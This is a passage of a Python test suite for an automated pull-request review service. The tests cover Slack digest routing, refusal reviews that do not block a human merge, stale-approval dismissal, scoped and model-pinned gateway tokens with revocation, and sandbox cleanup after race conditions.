        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    stamphog_chain.recorder.repo_files[("acme/aardvark", "owners.yaml")] = _STANDUP_REGISTRY
    stamphog_chain.recorder.repo_files[("acme/widgets", "owners.yaml")] = (
        _OWNERS_YAML_HEAD + "teams:\n  team-devex:\n    slack: '#team-devex'\n"
    )
    _merged_pr_with_audience(
        team.id,
        StamphogRepoConfig.objects.for_team(team.id).get(repository=audience_repository),
        number=101,
        audience_key="team-devex",
    )
    fakes.FakeSlackIntegration.reset(channels=_DEVEX_WORKSPACE)

    send_daily_digests()

    assert DigestRun.objects.for_team(team.id).get(audience_key="team-devex").slack_channel_id == expected_channel


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_daily_digest_posts_to_a_name_matched_channel_it_was_never_invited_to(
    team, stamphog_chain: StamphogChain
) -> None:
    # A team's first digest must land without anyone wiring it up: the audience_key name-matches a
    # workspace channel, the app joins one it was never invited to, and the merged PR goes out on
    # that run rather than waiting on a human to flip a toggle nobody is watching.
    repo_config = _repo_config(team.id)
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    pr = PullRequest.objects.for_team(team.id).create(
        team_id=team.id,
        repo_config=repo_config,
        pr_number=101,
        title="Add util helper",
        author_login="devex-dev",
        pr_url=f"https://github.com/{REPO}/pull/101",
        merged_at=timezone.now(),
    )
    PullRequestAudience.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pr, audience_key="team-devex", reason=AudienceReason.OWNED
    )
    fakes.FakeSlackIntegration.reset(channels=[{"id": "C-DEVEX", "name": "team-devex"}], needs_join=["C-DEVEX"])

    send_daily_digests()

    assert fakes.FakeSlackIntegration.joined_channels == ["C-DEVEX"]

    run = DigestRun.objects.for_team(team.id).get(audience_key="team-devex")
    assert run.status == DigestRunStatus.COMPLETED
    assert (run.slack_channel_id, run.resolution_source) == ("C-DEVEX", ChannelResolutionSource.SLACK_NAME_MATCH)
    posted = fakes.FakeSlackIntegration.posted_messages
    # The channel gets the lead, and the change lines hang off it in a thread.
    assert [p["channel"] for p in posted] == ["C-DEVEX", "C-DEVEX"]
    assert [p["thread_ts"] for p in posted] == [None, "1234.5678"]
    # The thread's notification preview is the change itself, with the PR number only inside the link.
    assert posted[1]["text"] == "Add util helper"
    # The thread leads with whose judgment picked its contents, then one section per change.
    thread_blocks = posted[1]["blocks"]
    assert thread_blocks[0]["elements"][0]["text"] == _THREAD_LEAD
    sections = [b["text"]["text"] for b in thread_blocks if b.get("type") == "section"]
    assert any("/pull/101|" in text for text in sections)
    assert PullRequestAudience.objects.for_team(team.id).get(pull_request=pr).digest_run_id == run.id


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_repo_declared_digest_channel_routes_alongside_owning_teams(team, stamphog_chain: StamphogChain) -> None:
    # Regression guard: the repo-declared digest path. A repo that declares digest.channel in
    # .stamphog/policy.yml adds a "repo:" audience carrying every one of its merges, routed to the
    # declared channel via the STAMPHOG_CONFIG resolution source. It sits beside the owning teams
    # rather than replacing them, so a shared repo can feed both at once. Only the declared channel
    # exists in the workspace here, so it is the only one that posts.
    repo_config = _repo_config(team.id)
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    author, merged_head = "devex-dev", "sha-merged"
    stamphog_chain.recorder.policy_files[".stamphog/policy.yml"] = "digest:\n  channel: eng-merges\n"
    _make_pr_with_review(team.id, repo_config, number=101, author=author, approved_at_sha=merged_head)

    stamphog_chain.post_webhook(_merged_event(101, author, merged_head), delivery_id=str(uuid.uuid4()))
    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=101)
    assert sorted(_audience_keys(team.id, pr)) == sorted([f"repo:{REPO}", "team-devex"])

    fakes.FakeSlackIntegration.reset(channels=[{"id": "C-ENG", "name": "eng-merges"}])
    send_daily_digests()

    run = DigestRun.objects.for_team(team.id).get(audience_key=f"repo:{REPO}")
    assert run.resolution_source == ChannelResolutionSource.STAMPHOG_CONFIG
    assert {m["channel"] for m in fakes.FakeSlackIntegration.posted_messages} == {"C-ENG"}


@pytest.mark.parametrize(
    "channel_flags,expect_routed",
    [
        ({}, True),
        ({"is_ext_shared": True}, False),
        ({"is_pending_ext_shared": True}, False),
        ({"is_shared": True}, False),
    ],
    ids=["ordinary_channel_routes", "ext_shared_skipped", "pending_ext_shared_skipped", "org_shared_skipped"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_routing_skips_shared_channels(
    team, stamphog_chain: StamphogChain, channel_flags: dict, expect_routed: bool
) -> None:
    # A name match puts an audience_key onto a Slack channel nobody chose for it. A shared channel
    # (Slack Connect or org-shared) carrying that name would route internal PR digests to another
    # org — a leak. Only ordinary internal channels are matched this way.
    _repo_config(team.id)
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    fakes.FakeSlackIntegration.reset(channels=[{"id": "C-DEVEX", "name": "team-devex", **channel_flags}])

    context = build_routing_context(team.id)
    assert isinstance(context, RoutingContext)
    destination = resolve_destination(context, "team-devex", REPO)

    if expect_routed:
        assert destination is not None and destination.channel_id == "C-DEVEX"
    else:
        assert destination is None


@pytest.mark.parametrize(
    "live_head,expected_audience",
    [
        ("sha-merged", "team-devex"),
        ("sha-newer", ""),
        ("", ""),
    ],
    ids=["merged_at_approved_head_stamps", "merged_at_newer_head_not_stamped", "unconfirmable_head_not_stamped"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_post_verdict_stamps_digest_audience_only_at_approved_head(
    team, stamphog_chain: StamphogChain, live_head: str, expected_audience: str
) -> None:
    # Merge-before-approval race: if the PR already merged when the approval lands, post_verdict stamps
    # the digest audience — but ONLY when the PR's live head is exactly the head this run approved. An
    # approval covers one commit, so a PR pushed to (and merged at) a newer head, or one whose head can't
    # be confirmed, must not inherit digest eligibility from an approval that never saw that head. This
    # mirrors the webhook-side approved-at-head gate in _record_merged_pull_request. The matching-head
    # case also guards the original fix: the APPROVED verdict is saved first, then the stamp runs, so a
    # merged+approved PR reaches the digest even though the closed webhook saw no approved run yet.
    repo_config = _repo_config(team.id)
    approved_head = "sha-merged"
    stamphog_chain.recorder.register_pr(REPO, 101, _pr_object(101, "devex-dev", live_head))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev", merged_at=timezone.now()
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=approved_head,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": fakes.approved_engine_output(), "pr": _pr_object(101, "devex-dev", approved_head)},
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    pull_request.refresh_from_db()
    assert _audience_keys(team.id, pull_request) == ([expected_audience] if expected_audience else [])
    if expected_audience:
        run.refresh_from_db()
        assert run.verdict == ReviewVerdict.APPROVED
        # The digest has no diff of its own, so it reads what the reviewer wrote while it had one.
        assert run.change_summary.startswith("Docs gain a setup section")
        assert pull_request.summary_line == run.change_summary


def _path_denied_engine_output(deny_categories: list[str], verdict: str = "REFUSED") -> str:
    payload = {
        "final_verdict": verdict,
        "gates": [
            {"gate": "size", "passed": True, "message": "within ceiling"},
            {"gate": "deny-list", "passed": False, "message": "matches: infra_cicd"},
            {"gate": "tier", "passed": False, "message": "classified as T2-never"},
        ],
        "classification": {"deny_categories": deny_categories},
        "review_body": "Refused by stamphog.",
    }
    return json.dumps(payload)


_REFUSED_HEADLINE = "**Not approved — this change needs a human reviewer.**"


def _size_refused_engine_output() -> str:
    payload = {
        "final_verdict": "REFUSED",
        "gates": [{"gate": "size", "passed": False, "message": "over the ceiling"}],
        "review_body": "Refused by stamphog.",
    }
    return json.dumps(payload)


@pytest.mark.parametrize(
    "engine_output, trigger, expect_hint, expect_headline",
    [
        pytest.param(
            _refused_engine_output(),
            "label",
            "Push a fix to get another review.",
            _REFUSED_HEADLINE,
            id="reviewer-refusal",
        ),
        # A re-review of the same files refuses again, so the review must not invite one.
        pytest.param(
            _path_denied_engine_output(["infra_cicd", "migrations"]),
            "label",
            "gives the same result",
            _REFUSED_HEADLINE,
            id="path-deny",
        ),
        # A rerun of the Migration risk check at the same head can lift this deny.
        pytest.param(
            _path_denied_engine_output(["migrations"]),
            "label",
            "once the `Migration risk` check passes",
            _REFUSED_HEADLINE,
            id="migrations-only",
        ),
        pytest.param(
            _size_refused_engine_output(),
            "label",
            "or comment `@posthog stamp` once you have",
            _REFUSED_HEADLINE,
            id="size-refusal",
        ),
        # A deny that a pending check can lift waits for that check and re-reviews when it reports.
        pytest.param(
            _path_denied_engine_output(["deps_toolchain"], verdict="WAIT"),
            "label",
            None,
            "**Not approved yet — waiting on the conditions below.**",
            id="pending-check-wait",
        ),
        # A label on an admitted bot's PR starts no review, so the review must not ask for one.
        pytest.param(_refused_engine_output(), "bot_admission", None, _REFUSED_HEADLINE, id="admitted-bot"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_each_non_approval_posts_its_own_review(
    team,
    stamphog_chain: StamphogChain,
    engine_output: str,
    trigger: str,
    expect_hint: str | None,
    expect_headline: str,
) -> None:
    # Every verdict has to land in the Reviews section, the same list the approvals land in. A refusal
    # written into an edited issue comment notified nobody and sat in a different list from the
    # approval that later replaced it, so a stale refusal outlived the approval it contradicted. Each
    # run posts its own review, pinned to the head it judged, saying the outcome in words — the
    # engine's own body never does, and renders every gate row as a tick even on a refusal.
    repo_config = _repo_config(team.id)
    repo_config.review_mode = ReviewMode.LABEL
    repo_config.save()
    head_sha = "sha-refused"
    stamphog_chain.recorder.register_pr(REPO, 101, _pr_object(101, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )

    finished_hook = MagicMock(side_effect=RuntimeError("callback down"))
    for _ in range(2):
        run = ReviewRun.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            head_sha=head_sha,
            status=ReviewRunStatus.REVIEWING,
            output={"reviewer_raw": engine_output, "review_trigger": trigger},
        )
        # Twice per run: a Temporal retry after the post must not repeat the review.
        with patch(FINISHED_REVIEW_HOOKS, return_value=(finished_hook,)):
            _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))
            _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))
        run.refresh_from_db()
        finished = finished_hook.call_args.args[0]
        assert (finished.status, finished.verdict) == (run.status, run.verdict)

    writes = stamphog_chain.recorder.github_writes
    assert [w for w in writes if w["kind"] in ("issue_comment", "issue_comment_edit")] == []
    reviews = [w for w in writes if w["kind"] == "comment_review"]
    assert len(reviews) == 2
    for review in reviews:
        # COMMENT, never REQUEST_CHANGES: declining to auto-approve must not block a human merging.
        assert review["body"]["event"] == "COMMENT"
        assert review["body"]["commit_id"] == head_sha
        assert review["body"]["body"].startswith(expect_headline)
        # LABEL mode strips the trigger label, so the review has to say how to ask again.
        assert (expect_hint or "") in review["body"]["body"]
        # Both ways to ask, because a repo without the PostHog app cannot use the comment.
        for route in ("PostHog MCP", "@posthog stamp"):
            assert (route in review["body"]["body"]) is (expect_hint is not None)
    assert bool([w for w in writes if w["kind"] == "remove_label"]) is (expect_hint is not None)


@pytest.mark.parametrize(
    "comment_user_type,expect_patch",
    [("User", False), ("Bot", True)],
    ids=["user_planted_marker_ignored", "own_bot_comment_patched"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_sticky_comment_only_edits_the_apps_own_comment(
    stamphog_chain: StamphogChain, comment_user_type: str, expect_patch: bool
) -> None:
    # The sticky marker is visible in the comment source, so a user could plant it to make the bot PATCH
    # (hijack) their comment. Only a Bot-authored comment carrying the marker may be edited; a user's is
    # ignored and a fresh comment is posted. (App slug is unset in tests, so any Bot author qualifies.)
    # Verdicts no longer upsert, so the remaining caller is the bot-author label cleanup.
    stamphog_chain.recorder.issue_comments[(REPO, 101)] = [
        {
            "id": 4242,
            "body": f"{STICKY_COMMENT_MARKER}\nstatus",
            "user": {"login": "someone", "type": comment_user_type},
        }
    ]

    StamphogGitHubClient(INSTALLATION_ID).upsert_sticky_comment(REPO, 101, "status")

    writes = stamphog_chain.recorder.github_writes
    patched = [w for w in writes if w["kind"] == "issue_comment_edit"]
    posted = [w for w in writes if w["kind"] == "issue_comment"]
    if expect_patch:
        assert len(patched) == 1
        assert posted == []
    else:
        assert patched == []
        assert len(posted) == 1


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_label_mode_synchronize_without_label_dismisses_stale_approval(team, stamphog_chain: StamphogChain) -> None:
    # LABEL-mode bypass: a synchronize without the trigger label is skipped before the review workflow,
    # so its dismiss_stale_approvals step never runs. The stale-approval retraction must still happen on
    # the skip path — otherwise removing the label + pushing commits leaves an old approval standing.
    repo_config = _repo_config(team.id)
    repo_config.review_mode = ReviewMode.LABEL
    repo_config.save()
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    prior = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha-old",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.APPROVED,
        posted_review_id=777,
    )

    event = fakes.build_pull_request_event(
        action="synchronize",
        installation_id=INSTALLATION_ID,
        repo=REPO,
        number=101,
        title="PR 101",
        body="body",
        author_login="devex-dev",
        head_sha="sha-new",
        head_ref="feat/pr-101",
        base_sha=BASE_SHA,
    )
    status = stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))
    assert status == 202

    dismissals = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "dismiss_review"]
    assert len(dismissals) == 1
    assert dismissals[0]["review_id"] == 777
    prior.refresh_from_db()
    assert prior.approval_dismissed_at is not None
    # The review itself stays gated: no new run is queued because the trigger label is absent.
    assert ReviewRun.objects.for_team(team.id).exclude(id=prior.id).count() == 0


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_inbox_review_approves_a_selfdriving_draft_pr_end_to_end(team, stamphog_chain: StamphogChain) -> None:
    # The receiver-leg chain, no webhook involved: process_inbox_pr_review -> real branch-linkage
    # match against the run's server-stamped state -> run stamped with inbox provenance -> real
    # activities -> sandbox context carries self_driving_review -> a real APPROVE posted on the
    # bot-authored DRAFT PR, pinned to its head. This is where the provenance-to-engine threading
    # is verified end to end — drop any link (branch not stamped, provenance not stamped, flag not
    # passed into the invocation) and the engine refuses the bot author instead of approving. The
    # linked run is COMPLETED, the normal end state right after the PR opens.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_branch = "posthog-self-driving/fix-the-thing-3f9a2c"
    pr_object = _pr_object(120, "posthog-code[bot]", "sha120a")
    pr_object["draft"] = True
    pr_object["state"] = "open"
    pr_object["user"]["type"] = "Bot"
    # Server-attested identity: the receiver requires a repo-native head authored by the App bot,
    # on the head branch the server pre-assigned to the implementation run.
    pr_object["head"]["repo"] = {"full_name": REPO}
    pr_object["head"]["ref"] = head_branch
    recorder.register_pr(REPO, 120, pr_object, _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"

    report = SignalReport.objects.create(
        team=team, status=SignalReport.Status.IN_PROGRESS, signal_count=1, total_weight=1.0
    )
    task = Task.objects.create(
        team=team,
        title="Implementation: fix the thing",
        description="",
        origin_product=Task.OriginProduct.SIGNAL_REPORT,
        repository=REPO,
        signal_report=report,
        internal=True,
    )
    task_run = TaskRun.objects.create(
        task=task,
        team=team,
        status=TaskRun.Status.COMPLETED,
        state={"ai_stage": "implementation", "self_driving_head_branch": head_branch},
    )

    with (
        override_settings(GITHUB_APP_SLUG="posthog-code"),
        # An opted-in reviewer for the execution-time re-check (fail-closed when unregistered).
        patch(
            "products.stamphog.backend.facade.inbox_hooks._inbox_acting_reviewer_resolver",
            lambda team_id, report_id, created_by: 777,
        ),
    ):
        process_inbox_pr_review(
            team_id=team.id,
            pr_url=f"https://github.com/{REPO}/pull/120",
            repository=REPO,
            acting_user_id=777,
            signal_report_id=str(report.id),
            task_run_id=str(task_run.id),
        )

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.verdict == ReviewVerdict.APPROVED

    context = json.loads(dict(stamphog_chain.sandbox_writes)[STAMPHOG_SANDBOX_CONTEXT_PATH].decode())
    assert context["self_driving_review"] is True
    # Trust-signal adaptation: the machine user's merged-PR history must not feed familiarity.
    assert context["author_pr_numbers"] == []

    # The provenance must also reach the env stamp — it's what segments these runs in analytics.
    sandbox_env = stamphog_chain.sandbox_class.created_configs[0].environment_variables
    assert json.loads(sandbox_env["STAMPHOG_EXTRA_PROPERTIES"])["stamphog_self_driving_review"] is True

    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    assert len(approvals) == 1
    assert approvals[0]["body"]["commit_id"] == "sha120a"


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mint_pins_allowed_models_when_configured(team, stamphog_chain: StamphogChain) -> None:
    # A configured model list rides the mint request so a leaked token can call nothing else.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 118, "sha118a")
    minted = {"token": "phe_run", "allowed_models": ["anthropic/claude-sonnet-5-5", "anthropic/claude-haiku-4-5"]}
    mint = MagicMock(return_value=_mint_response(201, minted))

    with (
        override_settings(
            **_GO_GATEWAY_SETTINGS, STAMPHOG_REVIEWER_TOKEN_ALLOWED_MODELS=["claude-sonnet-5-5", "claude-haiku-4-5", ""]
        ),
        patch.object(activities.requests, "post", mint),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    # Empty entries (a trailing comma in the env value) never reach the gateway, which would 400.
    assert mint.call_args_list[0].kwargs["json"]["allowed_models"] == ["claude-sonnet-5-5", "claude-haiku-4-5"]
    assert (STAMPHOG_SANDBOX_GATEWAY_TOKEN_PATH, b"phe_run") in stamphog_chain.sandbox_writes


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mint_omits_allowed_models_by_default(team, stamphog_chain: StamphogChain) -> None:
    # Unset means unpinned: the field is absent, never an empty list (which the gateway rejects).
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 119, "sha119a")
    mint = MagicMock(return_value=_mint_response(201, {"token": "phe_run"}))

    with (
        override_settings(**_GO_GATEWAY_SETTINGS, STAMPHOG_REVIEWER_TOKEN_ALLOWED_MODELS=[]),
        patch.object(activities.requests, "post", mint),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    assert "allowed_models" not in mint.call_args_list[0].kwargs["json"]
    # No pin was asked for, so a missing echo is not a dropped pin and the review runs.
    assert (STAMPHOG_SANDBOX_GATEWAY_TOKEN_PATH, b"phe_run") in stamphog_chain.sandbox_writes


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mint_fails_closed_when_the_gateway_ignores_the_model_pin(team, stamphog_chain: StamphogChain) -> None:
    # A gateway replica that predates the pin field ignores it and mints an unpinned token. The
    # token is revoked and the run fails: a sandbox never sees a credential looser than asked for.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 120, "sha120a")
    mint = MagicMock(side_effect=[_mint_response(201, {"token": "phe_run"}), _mint_response(200, {"revoked": True})])
    unpinned_before = gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="unpinned")._value.get()
    ok_before = gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="ok")._value.get()
    error_before = gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="error")._value.get()

    with (
        override_settings(**_GO_GATEWAY_SETTINGS, STAMPHOG_REVIEWER_TOKEN_ALLOWED_MODELS=["claude-sonnet-5-5"]),
        patch.object(activities.requests, "post", mint),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "model pin" in (run.error or "")
    _assert_no_review_ran(stamphog_chain)
    _, revoke_call = mint.call_args_list
    assert revoke_call.args == ("https://ai-gateway.test/v1/tokens/revoke",)
    assert revoke_call.kwargs["json"] == {"token": "phe_run"}
    # One mint counts once: unpinned, never ok or error as well.
    assert gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="unpinned")._value.get() == unpinned_before + 1
    assert gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="ok")._value.get() == ok_before
    assert gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="error")._value.get() == error_before


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mint_retries_a_network_error_and_records_the_outcome(team, stamphog_chain: StamphogChain) -> None:
    # A transport blip (timeout, reset) is retried once and the review proceeds; the attempt carries
    # the bounded timeout, and the counter records the outcome the operator will watch.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 122, "sha122a")
    mint = MagicMock(
        side_effect=[
            requests.ConnectionError("reset"),
            _mint_response(201, {"token": "phe_run"}),
            _mint_response(200, {"revoked": True}),
        ]
    )
    ok_before = gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="ok")._value.get()

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.object(activities.requests, "post", mint),
        patch.object(activities.time, "sleep") as sleep,
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    assert (STAMPHOG_SANDBOX_GATEWAY_TOKEN_PATH, b"phe_run") in stamphog_chain.sandbox_writes
    assert [call.args[0] for call in mint.call_args_list] == [
        "https://ai-gateway.test/v1/tokens",
        "https://ai-gateway.test/v1/tokens",
        "https://ai-gateway.test/v1/tokens/revoke",
    ]
    assert all(call.kwargs["timeout"] == 3 for call in mint.call_args_list)
    sleep.assert_called_once()
    assert gateway_tokens.AI_GATEWAY_TOKEN_MINTS.labels(result="ok")._value.get() == ok_before + 1


def test_product_tag_matches_the_engine_blob() -> None:
    # The mint pins the product and the shipped engine stamps the same word in its properties blob;
    # the two are hand-typed in different packages, so bind them here where both are visible.
    engine_gateway = Path(activities.__file__).resolve().parents[2] / "packages" / "pr-approval-agent" / "gateway.py"
    assert f'AI_PRODUCT = "{gateway_tokens.STAMPHOG_AI_PRODUCT}"' in engine_gateway.read_text()


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_scoped_token_is_revoked_when_the_sandbox_phase_fails(team, stamphog_chain: StamphogChain) -> None:
    # The revoke exists for the runs that end badly: a review whose sandbox phase fails still had a
    # live token minted for it, and the token dies with the attempt.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 123, "sha123a")
    broken_sandbox = fakes.make_fake_sandbox_class(fakes.approved_engine_output())
    broken_sandbox.reviewer_exit_code = 1
    mint = MagicMock(side_effect=[_mint_response(201, {"token": "phe_run"}), _mint_response(200, {"revoked": True})])

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.object(activities.requests, "post", mint),
        patch(
            "products.stamphog.backend.temporal.activities.get_sandbox_class_for_backend",
            lambda backend: broken_sandbox,
        ),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert (run.error or "").startswith("SandboxPhaseError")
    _, revoke_call = mint.call_args_list
    assert revoke_call.args == ("https://ai-gateway.test/v1/tokens/revoke",)
    assert revoke_call.kwargs["json"] == {"token": "phe_run"}


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_an_ineffective_revoke_is_logged(team, stamphog_chain: StamphogChain) -> None:
    # The gateway answers 200 with revoked=false when nothing matched; that is the one signal that
    # revocation is broken, so it must reach the warning like a transport failure does.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 124, "sha124a")
    mint = MagicMock(side_effect=[_mint_response(201, {"token": "phe_run"}), _mint_response(200, {"revoked": False})])

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.object(activities.requests, "post", mint),
        patch.object(activities.activity.logger, "warning") as warning,
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    assert any(
        "Could not revoke the reviewer token (no such token)" in str(call.args[0]) for call in warning.call_args_list
    )


@pytest.mark.parametrize(
    "gateway_url",
    ["https://llm-gateway.test/stamphog/v1", "http://ai-gateway.test/v1"],
    ids=["legacy_product_path", "plain_http"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_key_with_an_unusable_gateway_url_fails_before_the_mint(
    team, stamphog_chain: StamphogChain, gateway_url: str
) -> None:
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 126, "sha126a")
    mint = MagicMock()

    with (
        override_settings(AI_GATEWAY_URL=gateway_url, AI_GATEWAY_API_KEY="phs_stamphog_mint"),
        patch.object(activities.requests, "post", mint),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "AI_GATEWAY_URL" in (run.error or "")
    mint.assert_not_called()
    assert not stamphog_chain.sandbox_class.created_configs


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_overlapping_activities_keep_each_others_output_keys(team, stamphog_chain: StamphogChain) -> None:
    # The sandbox activity runs beside the context fetch, the pre-check and the bot polls. A write
    # from a copy loaded before another activity's write must not drop that activity's keys, such as
    # the sandbox claim that stops a retry from paying for a second sandbox.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=130, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha130", status=ReviewRunStatus.REVIEWING
    )
    stale_copy = ReviewRun.objects.for_team(team.id).get(id=run.id)

    activities._merge_run_output(run, {"sandbox_started_at": "2026-09-25T10:00:00+00:00"})
    activities._merge_run_output(stale_copy, {"pr_reactions": []})

    stored = ReviewRun.objects.for_team(team.id).get(id=run.id).output
    assert stored == {"sandbox_started_at": "2026-09-25T10:00:00+00:00", "pr_reactions": []}


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_post_verdict_keeps_output_keys_written_while_it_runs(team, stamphog_chain: StamphogChain) -> None:
    # A fast verdict posts while the sandbox start can still be writing sandbox_id. The teardown reads
    # that id, so a post_verdict save from its earlier copy would leak the sandbox.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 131, "sha131a")
    record_write = stamphog_chain.recorder._record_write

    def record_and_race(kind: str, repo: str, number: int, body: dict | None) -> fakes.FakeResponse:
        if kind == "approve_review":
            run = ReviewRun.objects.for_team(team.id).latest("created_at")
            activities._merge_run_output(run, {"sandbox_id": "sb-late"})
        return record_write(kind, repo, number, body)

    with patch.object(stamphog_chain.recorder, "_record_write", side_effect=record_and_race):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.output["sandbox_id"] == "sb-late"
    assert run.output["timings_captured"] is True


@pytest.mark.parametrize(
    "status", [ReviewRunStatus.GATED, ReviewRunStatus.FAILED, ReviewRunStatus.COMPLETED, ReviewRunStatus.SUPERSEDED]
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_late_sandbox_start_leaves_a_finished_run_alone(
    team, stamphog_chain: StamphogChain, status: ReviewRunStatus
) -> None:
    # The start runs beside the pre-check, so a queued start can begin after a fast verdict or a
    # failure is saved. Flipping that run back to REVIEWING would leave it non-terminal for good.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=132, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha132", status=status
    )

    result = _run_activity(start_review_sandbox, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result == {"skipped": "terminal"}
    assert ReviewRun.objects.for_team(team.id).get(id=run.id).status == status
    assert not stamphog_chain.sandbox_class.created_configs


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_sandbox_created_after_its_teardown_tears_itself_down(team, stamphog_chain: StamphogChain) -> None:
    # A start that outlives its activity timeout, or a cancelled workflow, can finish the create after
    # the workflow's teardown found no sandbox id. The late sandbox must not run until its TTL.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=133, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha133", status=ReviewRunStatus.REVIEWING
    )
    inp = ReviewSandboxInput(review_run_id=str(run.id), team_id=team.id, sandbox_id="")

    assert _run_activity(destroy_review_sandbox, inp) == {"destroyed": False}
    with (
        patch.object(activities, "_destroy_sandbox_in_background", lambda sandbox, run_id: sandbox.destroy()),
        pytest.raises(SandboxPhaseError),
    ):
        _run_activity(start_review_sandbox, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert len(stamphog_chain.sandbox_class.created_configs) == 1
    assert stamphog_chain.sandbox_class.destroy_returned


BROADCAST_CHANNEL = "C0BROADCAST"
VERDICT_POSTED_AT = datetime(2026, 1, 5, tzinfo=UTC)


def _escalated_engine_output() -> str:
    return json.dumps(
        {
